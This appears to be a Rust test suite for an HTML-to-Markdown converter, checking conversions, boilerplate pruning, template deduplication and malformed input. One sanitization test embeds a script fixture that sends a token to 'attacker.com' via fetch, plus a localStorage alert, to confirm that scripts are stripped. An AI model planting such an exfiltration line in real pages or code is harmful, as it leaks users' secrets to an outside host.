//! Comprehensive integration test suite porting and expanding Firecrawl's
//! test fixtures, edge cases, boilerplate sanitization, template deduplication,
//! and adversarial malformed HTML handling.
//!
//! Ported and adapted from:
//! - `/home/socol/Workspace/firecrawl/apps/go-html-to-md-service/handler_test.go`
//! - `/home/socol/Workspace/firecrawl/apps/api/src/__tests__`

use webfold::{links, render, to_blocks, Template};

/// Helper to convert HTML string to rendered Markdown with no template deduplication.
fn html_to_markdown(html: &str, base_url: &str) -> String {
    let blocks = to_blocks(html, base_url);
    let (md, _, _) = render(&blocks, None, 1);
    md
}

/// Helper to convert HTML and return (markdown, kept_blocks, dropped_blocks).
fn html_to_markdown_stats(html: &str, base_url: &str) -> (String, usize, usize) {
    let blocks = to_blocks(html, base_url);
    render(&blocks, None, 1)
}

// ============================================================================
// 1. Standard HTML to Markdown Conversions
// ============================================================================

mod standard_conversions {
    use super::*;

    #[test]
    fn test_paragraphs_single_and_multiple() {
        // Single paragraph
        let html_single = "<p>Hello, World!</p>";
        let md_single = html_to_markdown(html_single, "https://example.com");
        assert_eq!(md_single, "Hello, World!");

        // Multiple paragraphs separated by markdown seams (\n\n)
        let html_multi = "<p>First paragraph.</p><p>Second paragraph.</p><p>Third paragraph.</p>";
        let md_multi = html_to_markdown(html_multi, "https://example.com");
        assert_eq!(
            md_multi,
            "First paragraph.\n\nSecond paragraph.\n\nThird paragraph."
        );

        // Paragraph with line break <br>
        let html_br = "<p>Line one<br>Line two</p>";
        let md_br = html_to_markdown(html_br, "https://example.com");
        assert!(md_br.contains("Line one  \nLine two"));

        // Paragraph with horizontal rule <hr>
        let html_hr = "<p>Section Above</p><hr><p>Section Below</p>";
        let md_hr = html_to_markdown(html_hr, "https://example.com");
        assert_eq!(md_hr, "Section Above\n\n---\n\nSection Below");
    }

    #[test]
    fn test_headings_h1_through_h6() {
        let html = r#"
            <h1>Heading Level 1</h1>
            <p>Intro text</p>
            <h2>Heading Level 2</h2>
            <p>Section text</p>
            <h3>Heading Level 3</h3>
            <h4>Heading Level 4</h4>
            <h5>Heading Level 5</h5>
            <h6>Heading Level 6</h6>
        "#;
        let md = html_to_markdown(html, "https://example.com");

        assert!(md.contains("# Heading Level 1"));
        assert!(md.contains("## Heading Level 2"));
        assert!(md.contains("### Heading Level 3"));
        assert!(md.contains("#### Heading Level 4"));
        assert!(md.contains("##### Heading Level 5"));
        assert!(md.contains("###### Heading Level 6"));
        assert!(md.contains("Intro text"));
        assert!(md.contains("Section text"));

        // Heading with inline code and bold inside
        let html_inline = "<h2>Heading with <code>API</code> and <strong>Bold</strong></h2>";
        let md_inline = html_to_markdown(html_inline, "https://example.com");
        assert_eq!(md_inline, "## Heading with `API` and **Bold**");
    }

    #[test]
    fn test_emphasis_bold_and_italics() {
        // Strong tag
        let html_strong = "<p>This is <strong>strong</strong> text.</p>";
        assert_eq!(
            html_to_markdown(html_strong, "https://example.com"),
            "This is **strong** text."
        );

        // B tag
        let html_b = "<p>This is <b>bold</b> text.</p>";
        assert_eq!(
            html_to_markdown(html_b, "https://example.com"),
            "This is **bold** text."
        );

        // Em tag
        let html_em = "<p>This is <em>italicized</em> text.</p>";
        assert_eq!(
            html_to_markdown(html_em, "https://example.com"),
            "This is *italicized* text."
        );

        // I tag
        let html_i = "<p>This is <i>italic</i> text.</p>";
        assert_eq!(
            html_to_markdown(html_i, "https://example.com"),
            "This is *italic* text."
        );

        // Nested bold and italic
        let html_nested_strong_em = "<p>Nested <strong><em>bold and italic</em></strong> here.</p>";
        assert_eq!(
            html_to_markdown(html_nested_strong_em, "https://example.com"),
            "Nested ***bold and italic*** here."
        );

        // Multiple emphasis spans in one paragraph
        let html_multi_span = "<p>Start <b>one</b> and <i>two</i> then <strong>three</strong>.</p>";
        assert_eq!(
            html_to_markdown(html_multi_span, "https://example.com"),
            "Start **one** and *two* then **three**."
        );
    }

    #[test]
    fn test_inline_code() {
        let html = "<p>Run <code>npm install firecrawl</code> to get started.</p>";
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "Run `npm install firecrawl` to get started.");

        let html_multi =
            "<p>Use <code>let</code> or <code>const</code>, avoid <code>var</code>.</p>";
        let md_multi = html_to_markdown(html_multi, "https://example.com");
        assert_eq!(md_multi, "Use `let` or `const`, avoid `var`.");
    }

    #[test]
    fn test_fenced_code_blocks() {
        // Simple pre code
        let html_simple = "<pre><code>console.log('hello, world!');</code></pre>";
        let md_simple = html_to_markdown(html_simple, "https://example.com");
        assert_eq!(md_simple, "```\nconsole.log('hello, world!');\n```");

        // Multiline code block with preserved indentation
        let html_multiline = "<pre><code>function add(a, b) {\n    // Indented body\n    return a + b;\n}</code></pre>";
        let md_multiline = html_to_markdown(html_multiline, "https://example.com");
        assert_eq!(
            md_multiline,
            "```\nfunction add(a, b) {\n    // Indented body\n    return a + b;\n}\n```"
        );

        // Code block containing special characters (properly entity-encoded in HTML)
        let html_special =
            "<pre><code>if (x &lt; 10 &amp;&amp; y &gt; 20) { return true; }</code></pre>";
        let md_special = html_to_markdown(html_special, "https://example.com");
        assert_eq!(
            md_special,
            "```\nif (x < 10 && y > 20) { return true; }\n```"
        );

        // Plain pre tag without code child
        let html_pre_only = "<pre>raw formatted text</pre>";
        let md_pre_only = html_to_markdown(html_pre_only, "https://example.com");
        assert_eq!(md_pre_only, "```\nraw formatted text\n```");
    }

    #[test]
    fn test_links_and_relative_url_resolution() {
        let base = "https://docs.example.com/v1/guide";

        // Absolute URL
        let html_abs = "<a href=\"https://api.example.com/v1/auth\">Auth API</a>";
        let md_abs = html_to_markdown(html_abs, base);
        assert_eq!(md_abs, "[Auth API](https://api.example.com/v1/auth)");

        // Relative URL with leading slash (resolved to origin)
        let html_root_rel = "<a href=\"/dashboard/settings\">Settings</a>";
        let md_root_rel = html_to_markdown(html_root_rel, base);
        assert_eq!(
            md_root_rel,
            "[Settings](https://docs.example.com/dashboard/settings)"
        );

        // Relative URL without leading slash (resolved against base directory)
        let html_dir_rel = "<a href=\"installation\">Installation</a>";
        let md_dir_rel = html_to_markdown(html_dir_rel, base);
        assert_eq!(
            md_dir_rel,
            "[Installation](https://docs.example.com/v1/installation)"
        );

        // Protocol-relative URL
        let html_proto_rel = "<a href=\"//cdn.example.com/bundle.js\">Bundle</a>";
        let md_proto_rel = html_to_markdown(html_proto_rel, base);
        assert_eq!(md_proto_rel, "[Bundle](//cdn.example.com/bundle.js)");

        // Hash anchor link (preserved as-is)
        let html_hash = "<a href=\"#prerequisites\">Prerequisites</a>";
        let md_hash = html_to_markdown(html_hash, base);
        assert_eq!(md_hash, "[Prerequisites](#prerequisites)");

        // JavaScript link (preserved as-is)
        let html_js = "<a href=\"javascript:void(0)\">Action</a>";
        let md_js = html_to_markdown(html_js, base);
        assert_eq!(md_js, "[Action](javascript:void(0))");

        // Verify Block.links collects all resolved targets
        let html_multi_link = r#"
            <p><a href="/a">Link A</a></p>
            <p><a href="/b">Link B</a></p>
            <p><a href="https://external.org/c">Link C</a></p>
        "#;
        let blocks = to_blocks(html_multi_link, base);
        let collected_links = links(&blocks);
        assert_eq!(
            collected_links,
            vec![
                "https://docs.example.com/a",
                "https://docs.example.com/b",
                "https://external.org/c"
            ]
        );
    }

    #[test]
    fn test_images() {
        let base = "https://example.com/blog/article";

        // Absolute image source
        let html_abs = "<img src=\"https://static.example.com/hero.jpg\" alt=\"Hero banner\">";
        let md_abs = html_to_markdown(html_abs, base);
        assert_eq!(
            md_abs,
            "![Hero banner](https://static.example.com/hero.jpg)"
        );

        // Relative image source with leading slash
        let html_rel = "<img src=\"/images/logo.png\" alt=\"Logo\">";
        let md_rel = html_to_markdown(html_rel, base);
        assert_eq!(md_rel, "![Logo](https://example.com/images/logo.png)");

        // Image inside a link
        let html_linked =
            "<a href=\"https://example.com\"><img src=\"/btn.png\" alt=\"Click Here\"></a>";
        let md_linked = html_to_markdown(html_linked, base);
        assert_eq!(
            md_linked,
            "[![Click Here](https://example.com/btn.png)](https://example.com)"
        );
    }

    #[test]
    fn test_unordered_and_ordered_lists() {
        // Unordered list
        let html_ul = r#"
            <ul>
                <li>Apple</li>
                <li>Banana</li>
                <li>Cherry</li>
            </ul>
        "#;
        let md_ul = html_to_markdown(html_ul, "https://example.com");
        assert_eq!(md_ul, "- Apple\n\n- Banana\n\n- Cherry");

        // Ordered list
        let html_ol = r#"
            <ol>
                <li>Step 1</li>
                <li>Step 2</li>
                <li>Step 3</li>
            </ol>
        "#;
        let md_ol = html_to_markdown(html_ol, "https://example.com");
        assert_eq!(md_ol, "1. Step 1\n\n1. Step 2\n\n1. Step 3");

        // Nested unordered list
        let html_nested_ul = r#"
            <ul>
                <li>Parent Item
                    <ul>
                        <li>Child Item A</li>
                        <li>Child Item B</li>
                    </ul>
                </li>
            </ul>
        "#;
        let md_nested_ul = html_to_markdown(html_nested_ul, "https://example.com");
        assert_eq!(
            md_nested_ul,
            "- Parent Item\n\n  - Child Item A\n\n  - Child Item B"
        );

        // 3-level deep nested list
        let html_nested_3 = r#"
            <ul>
                <li>Level 1
                    <ul>
                        <li>Level 2
                            <ul>
                                <li>Level 3</li>
                            </ul>
                        </li>
                    </ul>
                </li>
            </ul>
        "#;
        let md_nested_3 = html_to_markdown(html_nested_3, "https://example.com");
        assert_eq!(md_nested_3, "- Level 1\n\n  - Level 2\n\n    - Level 3");

        // List item with formatting
        let html_formatted_li =
            "<ul><li>Item with <b>bold</b> and <a href=\"https://example.com\">link</a></li></ul>";
        let md_formatted_li = html_to_markdown(html_formatted_li, "https://example.com");
        assert_eq!(
            md_formatted_li,
            "- Item with **bold** and [link](https://example.com)"
        );
    }

    #[test]
    fn test_blockquotes() {
        // Single blockquote
        let html_single = "<blockquote>Design is how it works.</blockquote>";
        let md_single = html_to_markdown(html_single, "https://example.com");
        assert_eq!(md_single, "> Design is how it works.");

        // Multiple blockquotes
        let html_multi =
            "<blockquote>First quote</blockquote><blockquote>Second quote</blockquote>";
        let md_multi = html_to_markdown(html_multi, "https://example.com");
        assert_eq!(md_multi, "> First quote\n\n> Second quote");
    }

    #[test]
    fn test_blockquote_nested_blocks() {
        let html = "<p>Before</p><blockquote><p>First</p><div><p>Second<br>line</p></div><blockquote><p>Nested</p></blockquote><h2>Title</h2><ul><li>Item</li></ul><p>Last</p></blockquote><p>After</p></blockquote><p>Still outside</p>";
        assert_eq!(
            html_to_markdown(html, "https://example.com"),
            "Before\n\n> First\n\n> Second  \n> line\n\n> > Nested\n\n> ## Title\n\n> - Item\n\n> Last\n\nAfter\n\nStill outside"
        );
        let hidden = "<blockquote hidden><blockquote>Hidden</blockquote></blockquote><blockquote><p>Visible</p></blockquote><p>Outside</p>";
        assert_eq!(html_to_markdown(hidden, ""), "> Visible\n\nOutside");
    }

    #[test]
    fn test_pre_code_language_classes() {
        for class in [
            "language-python",
            "highlight lang-python numbered",
            "language- lang-python",
        ] {
            let html = format!("<pre><code class='{class}'>def hello():\n    print(&quot;hello&quot;)\n</code></pre>");
            assert_eq!(
                html_to_markdown(&html, ""),
                "```python\ndef hello():\n    print(\"hello\")\n```"
            );
        }
        for class in ["highlight", "language-", "language-py&#96;thon"] {
            let html = format!("<pre><code class='{class}'>plain</code></pre>");
            assert_eq!(html_to_markdown(&html, ""), "```\nplain\n```");
        }
        let html = "<code class='language-rust'>inline</code><pre>\n<code class='lang-rust'>let x = 1;</code></pre><pre><code>plain</code></pre>";
        assert_eq!(
            html_to_markdown(html, ""),
            "`inline`\n\n```rust\n\nlet x = 1;\n```\n\n```\nplain\n```"
        );
        assert_eq!(
            html_to_markdown(
                "<blockquote><pre><code class='lang-rust'>x\ny</code></pre></blockquote>",
                ""
            ),
            "> ```rust\n> x\n> y\n> ```"
        );
    }

    #[test]
    fn test_pre_code_source_whitespace_is_preserved() {
        for (source, expected) in [
            ("x", "```\nx\n```"),
            ("x\n", "```\nx\n```"),
            ("x\n\n", "```\nx\n\n```"),
            ("\nx\n", "```\n\nx\n```"),
            ("    x\n  y\n", "```\n    x\n  y\n```"),
            ("", "```\n```"),
            ("  ", "```\n  \n```"),
        ] {
            for html in [
                format!("<pre><code>{source}</code></pre>"),
                format!("<pre>{source}</pre>"),
            ] {
                assert_eq!(html_to_markdown(&html, ""), expected, "source: {source:?}");
            }
        }
    }

    #[test]
    fn test_tables() {
        let html = r#"
            <table>
                <tr>
                    <th>Feature</th>
                    <th>Status</th>
                </tr>
                <tr>
                    <td>Speed</td>
                    <td>High</td>
                </tr>
                <tr>
                    <td>Memory</td>
                    <td>Low</td>
                </tr>
            </table>
        "#;
        let md = html_to_markdown(html, "https://example.com");

        // Table headers and cells are formatted with pipe delimiters
        assert!(md.contains("Feature"));
        assert!(md.contains("Status"));
        assert!(md.contains("Speed"));
        assert!(md.contains("High"));
        assert!(md.contains("Memory"));
        assert!(md.contains("Low"));
        assert!(md.contains('|'));
    }

    #[test]
    fn test_html_entity_decoding() {
        // Standard XML named entities
        let html_named = "<p>&amp; &lt; &gt; &quot; &apos; &#39;</p>";
        let md_named = html_to_markdown(html_named, "https://example.com");
        assert_eq!(md_named, "& < > \" ' '");

        // Non-breaking space & typographic punctuation
        let html_typo = "<p>Alpha&nbsp;Beta &mdash; Gamma &ndash; Delta &hellip;</p>";
        let md_typo = html_to_markdown(html_typo, "https://example.com");
        assert_eq!(md_typo, "Alpha Beta — Gamma – Delta …");

        // Curly quotation marks and apostrophes
        let html_quotes = "<p>&ldquo;Hello World&rdquo; and &lsquo;It&rsquo;s fine&rsquo;</p>";
        let md_quotes = html_to_markdown(html_quotes, "https://example.com");
        assert_eq!(md_quotes, "“Hello World” and 'It's fine'");

        // Decimal numeric entities
        let html_dec = "<p>ASCII &#65;&#66;&#67; and dash &#8212;</p>";
        let md_dec = html_to_markdown(html_dec, "https://example.com");
        assert_eq!(md_dec, "ASCII ABC and dash —");

        // Hexadecimal numeric entities (lowercase #x and uppercase #X)
        let html_hex = "<p>Hex: &#x41; &#x3C; &#x26; &#x2014; &#X42;</p>";
        let md_hex = html_to_markdown(html_hex, "https://example.com");
        assert_eq!(md_hex, "Hex: A < & — B");

        // Entities decoded inside attribute values
        let html_attr = "<p><img src=\"/img.png\" alt=\"Rock &amp; Roll\"></p>";
        let md_attr = html_to_markdown(html_attr, "https://example.com");
        assert_eq!(md_attr, "![Rock & Roll](https://example.com/img.png)");
    }
}

// ============================================================================
// 2. Sanitization and Boilerplate Removal
// ============================================================================

mod sanitization_and_boilerplate {
    use super::*;

    #[test]
    fn test_script_tags_completely_stripped() {
        // Inline script block
        let html = r#"
            <p>Public article paragraph.</p>
            <script>
                var sensitiveToken = "secret_xyz_123";
                fetch("https://attacker.com/steal?key=" + sensitiveToken);
            </script>
            <p>Subsequent article paragraph.</p>
        "#;
        let md = html_to_markdown(html, "https://example.com");

        assert!(md.contains("Public article paragraph."));
        assert!(md.contains("Subsequent article paragraph."));
        // Script content MUST NEVER leak into markdown
        assert!(!md.contains("sensitiveToken"));
        assert!(!md.contains("secret_xyz_123"));
        assert!(!md.contains("attacker.com"));
        assert!(!md.contains("fetch"));
        assert!(!md.contains("script"));

        // Script with complex attributes and uppercase tag
        let html_attr = "<SCRIPT type=\"application/javascript\" async>alert(window.localStorage);</SCRIPT><p>Safe content</p>";
        let md_attr = html_to_markdown(html_attr, "https://example.com");
        assert_eq!(md_attr, "Safe content");
    }

    #[test]
    fn test_style_tags_completely_stripped() {
        let html = r#"
            <style>
                body { background-color: #000; font-family: sans-serif; }
                .ads, .promo { display: none !important; }
            </style>
            <h1>Real Article Title</h1>
            <p>Real article body.</p>
        "#;
        let md = html_to_markdown(html, "https://example.com");

        assert!(md.contains("# Real Article Title"));
        assert!(md.contains("Real article body."));
        // Style content MUST NEVER leak into markdown
        assert!(!md.contains("background-color"));
        assert!(!md.contains("font-family"));
        assert!(!md.contains("display: none"));
        assert!(!md.contains(".ads"));
        assert!(!md.contains("style"));
    }

    #[test]
    fn test_html_comments_stripped() {
        let html = "<p>Visible text <!-- secret internal debug comment --> and more text.</p>";
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "Visible text and more text.");
        assert!(!md.contains("secret internal debug comment"));

        // Multiline comment
        let html_multi = r#"
            <p>Before</p>
            <!--
                TODO: remove this confidential leak
                Author: Alice
            -->
            <p>After</p>
        "#;
        let md_multi = html_to_markdown(html_multi, "https://example.com");
        assert_eq!(md_multi, "Before\n\nAfter");
        assert!(!md_multi.contains("confidential"));
    }

    #[test]
    fn test_boilerplate_chrome_subtrees_pruned() {
        // Test pruning of <nav>, <header>, <footer>, <aside>, <form>, <button>, <dialog>, <select>
        let html = r#"
            <head>
                <title>Metadata Page Title</title>
            </head>
            <header>
                <h1>Site Brand Banner</h1>
                <p>Global marketing motto</p>
            </header>
            <nav>
                <ul>
                    <li><a href="/">Home</a></li>
                    <li><a href="/docs">Docs</a></li>
                </ul>
            </nav>
            <main>
                <article>
                    <h1>Core Editorial Content</h1>
                    <p>This is the substantive article body intended for readers.</p>
                </article>
            </main>
            <aside>
                <h3>Recommended Stories</h3>
                <p>Sponsored advertiser link</p>
            </aside>
            <form action="/subscribe" method="POST">
                <label>Email Newsletter</label>
                <input type="email" name="email">
                <button type="submit">Subscribe Now</button>
            </form>
            <dialog open>
                <p>Cookie consent notice</p>
                <button>Accept All</button>
            </dialog>
            <select>
                <option>Language English</option>
                <option>Language Spanish</option>
            </select>
            <footer>
                <p>Copyright 2026 All Rights Reserved.</p>
                <a href="/privacy">Privacy Policy</a>
            </footer>
        "#;

        let md = html_to_markdown(html, "https://example.com");

        // The real article content survives
        assert!(md.contains("# Core Editorial Content"));
        assert!(md.contains("This is the substantive article body intended for readers."));

        // All chrome elements dropped wholesale
        assert!(!md.contains("Site Brand Banner"));
        assert!(!md.contains("Global marketing motto"));
        assert!(!md.contains("Home"));
        assert!(!md.contains("Docs"));
        assert!(!md.contains("Recommended Stories"));
        assert!(!md.contains("Sponsored advertiser link"));
        assert!(!md.contains("Email Newsletter"));
        assert!(!md.contains("Subscribe Now"));
        assert!(!md.contains("Cookie consent notice"));
        assert!(!md.contains("Accept All"));
        assert!(!md.contains("Language English"));
        assert!(!md.contains("Copyright 2026 All Rights Reserved."));
        assert!(!md.contains("Privacy Policy"));
    }

    #[test]
    fn test_nested_drop_subtrees_do_not_leak() {
        // Deeply nested boilerplate subtrees
        let html = r#"
            <header>
                <nav>
                    <form>
                        <button>Click Inside Header Nav Form</button>
                    </form>
                </nav>
            </header>
            <p>Legitimate text outside chrome.</p>
        "#;
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "Legitimate text outside chrome.");
        assert!(!md.contains("Click Inside Header Nav Form"));
    }
}

// ============================================================================
// 3. Template Cross-Page Deduplication (Template)
// ============================================================================

mod template_deduplication {
    use super::*;

    #[test]
    fn test_cross_page_template_chrome_pruning() {
        // Pages that share chrome in <div> containers not caught by static tag pruning
        let page1 = r#"
            <div class="top-announcement-bar">Free shipping on all developer tool orders this week!</div>
            <div class="sidebar-navigation-box">Products | Documentation | Changelog | Community</div>
            <h1>Getting Started with Firecrawl and Webfold</h1>
            <p>This is the detailed tutorial for getting started with web scraping.</p>
            <div class="footer-legal-notice">Acme Inc. 123 Tech Blvd, San Francisco CA.</div>
        "#;

        let page2 = r#"
            <div class="top-announcement-bar">Free shipping on all developer tool orders this week!</div>
            <div class="sidebar-navigation-box">Products | Documentation | Changelog | Community</div>
            <h1>Advanced API Configuration Guide</h1>
            <p>Learn how to configure custom HTTP headers, proxy pools, and rate limits.</p>
            <div class="footer-legal-notice">Acme Inc. 123 Tech Blvd, San Francisco CA.</div>
        "#;

        let page3 = r#"
            <div class="top-announcement-bar">Free shipping on all developer tool orders this week!</div>
            <div class="sidebar-navigation-box">Products | Documentation | Changelog | Community</div>
            <h1>Pricing and Enterprise Support Plans</h1>
            <p>Everything you need to know about team seats and SLA guarantees.</p>
            <div class="footer-legal-notice">Acme Inc. 123 Tech Blvd, San Francisco CA.</div>
        "#;

        let b1 = to_blocks(page1, "https://example.com/docs/intro");
        let b2 = to_blocks(page2, "https://example.com/docs/advanced");
        let b3 = to_blocks(page3, "https://example.com/docs/pricing");

        // Fold all 3 pages into the Template
        let mut tmpl = Template::new();
        tmpl.fold(&b1);
        tmpl.fold(&b2);
        tmpl.fold(&b3);

        assert_eq!(tmpl.pages, 3);

        // Render page 1 with min_pages = 2 (anything appearing >= 2 pages is dropped as chrome)
        let (md1, kept1, dropped1) = render(&b1, Some(&tmpl), 2);

        // 3 chrome blocks dropped (announcement bar, sidebar nav, footer notice)
        // 2 content blocks kept (h1 title, paragraph body)
        assert_eq!(dropped1, 3);
        assert_eq!(kept1, 2);

        assert!(md1.contains("# Getting Started with Firecrawl and Webfold"));
        assert!(
            md1.contains("This is the detailed tutorial for getting started with web scraping.")
        );

        // Repeated chrome must NOT be in the rendered output
        assert!(!md1.contains("Free shipping on all developer tool orders this week!"));
        assert!(!md1.contains("Products | Documentation | Changelog | Community"));
        assert!(!md1.contains("Acme Inc. 123 Tech Blvd, San Francisco CA."));

        // Render page 2: retains its unique content, drops the chrome
        let (md2, kept2, dropped2) = render(&b2, Some(&tmpl), 2);
        assert_eq!(dropped2, 3);
        assert_eq!(kept2, 2);
        assert!(md2.contains("# Advanced API Configuration Guide"));
        assert!(md2.contains("Learn how to configure custom HTTP headers"));
        assert!(!md2.contains("Free shipping on all developer tool orders"));

        // Render page 3: retains its unique content, drops the chrome
        let (md3, kept3, dropped3) = render(&b3, Some(&tmpl), 2);
        assert_eq!(dropped3, 3);
        assert_eq!(kept3, 2);
        assert!(md3.contains("# Pricing and Enterprise Support Plans"));
        assert!(md3.contains("Everything you need to know about team seats"));
        assert!(!md3.contains("Free shipping on all developer tool orders"));
    }

    #[test]
    fn test_template_threshold_tuning() {
        let page1 = "<div>Common Block</div><p>Page 1 Unique</p>";
        let page2 = "<div>Common Block</div><p>Page 2 Unique</p>";

        let b1 = to_blocks(page1, "https://example.com/p1");
        let b2 = to_blocks(page2, "https://example.com/p2");

        let mut tmpl = Template::new();
        tmpl.fold(&b1);
        tmpl.fold(&b2);

        // With min_pages = 2, "Common Block" (freq = 2) is dropped
        let (md_drop, kept_drop, dropped_drop) = render(&b1, Some(&tmpl), 2);
        assert_eq!(dropped_drop, 1);
        assert_eq!(kept_drop, 1);
        assert_eq!(md_drop, "Page 1 Unique");

        // With min_pages = 3, threshold is higher than frequency (freq = 2 < 3), so nothing is dropped
        let (md_keep, kept_keep, dropped_keep) = render(&b1, Some(&tmpl), 3);
        assert_eq!(dropped_keep, 0);
        assert_eq!(kept_keep, 2);
        assert!(md_keep.contains("Common Block"));
        assert!(md_keep.contains("Page 1 Unique"));
    }
}

// ============================================================================
// 4. Adversarial and Malformed HTML
// ============================================================================

mod adversarial_and_malformed {
    use super::*;

    #[test]
    fn test_unclosed_tags() {
        // Unclosed paragraph followed by div
        let html_p = "<p>Unclosed paragraph <div>Another block";
        let md_p = html_to_markdown(html_p, "https://example.com");
        assert_eq!(md_p, "Unclosed paragraph\n\nAnother block");

        // Unclosed emphasis tag
        let html_emph = "<b>Unclosed bold text <p>Next paragraph</p>";
        let md_emph = html_to_markdown(html_emph, "https://example.com");
        assert!(md_emph.contains("**Unclosed bold text"));
        assert!(md_emph.contains("Next paragraph"));

        // Unclosed anchor tag
        let html_a = "<a href=\"https://example.com/unclosed\">Unclosed link text <p>Follow-up</p>";
        let md_a = html_to_markdown(html_a, "https://example.com");
        assert!(md_a.contains("[Unclosed link text"));
        assert!(md_a.contains("Follow-up"));

        // Unclosed pre tag
        let html_pre = "<pre><code>const x = 100;";
        let md_pre = html_to_markdown(html_pre, "https://example.com");
        assert!(md_pre.contains("```"));
        assert!(md_pre.contains("const x = 100;"));
    }

    #[test]
    fn test_mismatched_and_overlapping_tags() {
        // Overlapping inline formatting
        let html_overlap = "<p>Start <b><i>bold and italic</b></i> finish.</p>";
        let md_overlap = html_to_markdown(html_overlap, "https://example.com");
        assert!(md_overlap.contains("bold and italic"));
        assert!(md_overlap.contains("finish."));

        // Mismatched block containers
        let html_mismatched = "<div><p>Content in mismatched containers</div></p>";
        let md_mismatched = html_to_markdown(html_mismatched, "https://example.com");
        assert_eq!(md_mismatched, "Content in mismatched containers");
    }

    #[test]
    fn test_deeply_nested_tags() {
        // 50 levels of nested div blocks
        let mut deep_html = String::new();
        for _ in 0..50 {
            deep_html.push_str("<div>");
        }
        deep_html.push_str("<p>Deeply nested payload</p>");
        for _ in 0..50 {
            deep_html.push_str("</div>");
        }

        let md_deep = html_to_markdown(&deep_html, "https://example.com");
        assert_eq!(md_deep, "Deeply nested payload");
    }

    #[test]
    fn test_empty_and_whitespace_inputs() {
        // Completely empty string
        let (md_empty, kept_empty, dropped_empty) =
            html_to_markdown_stats("", "https://example.com");
        assert_eq!(md_empty, "");
        assert_eq!(kept_empty, 0);
        assert_eq!(dropped_empty, 0);

        // Whitespace only
        let (md_ws, kept_ws, dropped_ws) =
            html_to_markdown_stats("   \n\t\r\n   ", "https://example.com");
        assert_eq!(md_ws, "");
        assert_eq!(kept_ws, 0);
        assert_eq!(dropped_ws, 0);

        // Tags with whitespace only
        let (md_tag_ws, kept_tag_ws, dropped_tag_ws) =
            html_to_markdown_stats("<div>   </div><p>\n\t  \r</p>", "https://example.com");
        assert_eq!(md_tag_ws, "");
        assert_eq!(kept_tag_ws, 0);
        assert_eq!(dropped_tag_ws, 0);
    }

    #[test]
    fn test_raw_text_without_tags() {
        let raw_single = "This is plain text without any HTML markup.";
        let md_single = html_to_markdown(raw_single, "https://example.com");
        assert_eq!(md_single, "This is plain text without any HTML markup.");

        let raw_multiline = "Line one.\nLine two.\nLine three.";
        let md_multiline = html_to_markdown(raw_multiline, "https://example.com");
        assert_eq!(md_multiline, "Line one. Line two. Line three.");
    }

    #[test]
    fn test_truncated_tags_and_eof() {
        // A less-than at EOF has no tag-name start and remains literal text.
        let md_trunc1 = html_to_markdown("<p>Hello<", "https://example.com");
        assert_eq!(md_trunc1, "Hello<");

        // Tag truncated mid-tag name
        let md_trunc2 = html_to_markdown("<p>Hello<div", "https://example.com");
        assert_eq!(md_trunc2, "Hello");

        // Tag truncated mid-attribute
        let md_trunc3 = html_to_markdown("<a href=\"https://example.com", "https://example.com");
        assert_eq!(md_trunc3, "");

        // Unclosed HTML comment at EOF
        let md_trunc_comment = html_to_markdown(
            "<p>Start text<!-- unterminated comment",
            "https://example.com",
        );
        assert_eq!(md_trunc_comment, "Start text");
    }

    #[test]
    fn test_unquoted_and_malformed_attributes() {
        // Unquoted attribute value
        let html_unquoted = "<a href=https://example.com/unquoted>Unquoted Target</a>";
        let md_unquoted = html_to_markdown(html_unquoted, "https://example.com");
        assert_eq!(
            md_unquoted,
            "[Unquoted Target](https://example.com/unquoted)"
        );

        // Attribute without value
        let html_no_val = "<a href>No Value Link</a>";
        let md_no_val = html_to_markdown(html_no_val, "https://example.com");
        assert_eq!(md_no_val, "[No Value Link]()");
    }
}

// ============================================================================
// 5. Firecrawl Test Fixtures Parity
// ============================================================================

mod firecrawl_parity {
    use super::*;

    /// Directly ported from Firecrawl's Go test suite:
    /// `apps/go-html-to-md-service/handler_test.go` -> `TestConvertHTML_Success`
    #[test]
    fn test_firecrawl_simple_paragraph() {
        let html = "<p>Hello, World!</p>";
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "Hello, World!");
    }

    #[test]
    fn test_firecrawl_bold_text() {
        let html = "<p>This is <strong>bold</strong> text</p>";
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "This is **bold** text");
    }

    #[test]
    fn test_firecrawl_link() {
        let html = "<a href='https://example.com'>Example</a>";
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "[Example](https://example.com)");
    }

    #[test]
    fn test_firecrawl_code_block() {
        let html = "<pre><code>console.log('hello');</code></pre>";
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "```\nconsole.log('hello');\n```");
    }

    #[test]
    fn test_firecrawl_inline_code() {
        let html = "<code>const x = 1;</code>";
        let md = html_to_markdown(html, "https://example.com");
        assert_eq!(md, "`const x = 1;`");
    }

    /// Directly ported from Firecrawl's Go test suite:
    /// `apps/go-html-to-md-service/handler_test.go` -> `TestConverter_ComplexHTML`
    #[test]
    fn test_firecrawl_complex_html() {
        let test_html = r#"
        <div>
            <h1>Title</h1>
            <p>This is a paragraph with <strong>bold</strong> and <em>italic</em> text.</p>
            <ul>
                <li>Item 1</li>
                <li>Item 2</li>
            </ul>
            <pre><code class="language-javascript">console.log('hello');</code></pre>
        </div>
        "#;

        let md = html_to_markdown(test_html, "https://example.com");

        // Verify all key elements required by Firecrawl's test case are present
        let expected_elements = [
            "Title",
            "**bold**",
            "*italic*",
            "Item 1",
            "Item 2",
            "console.log('hello');",
        ];
        for elem in expected_elements {
            assert!(
                md.contains(elem),
                "Expected markdown to contain '{elem}', but got: '{md}'"
            );
        }

        assert!(md.contains("# Title"));
        assert!(md.contains("- Item 1"));
        assert!(md.contains("- Item 2"));
        assert!(md.contains("```javascript\nconsole.log('hello');\n```"));
    }
}
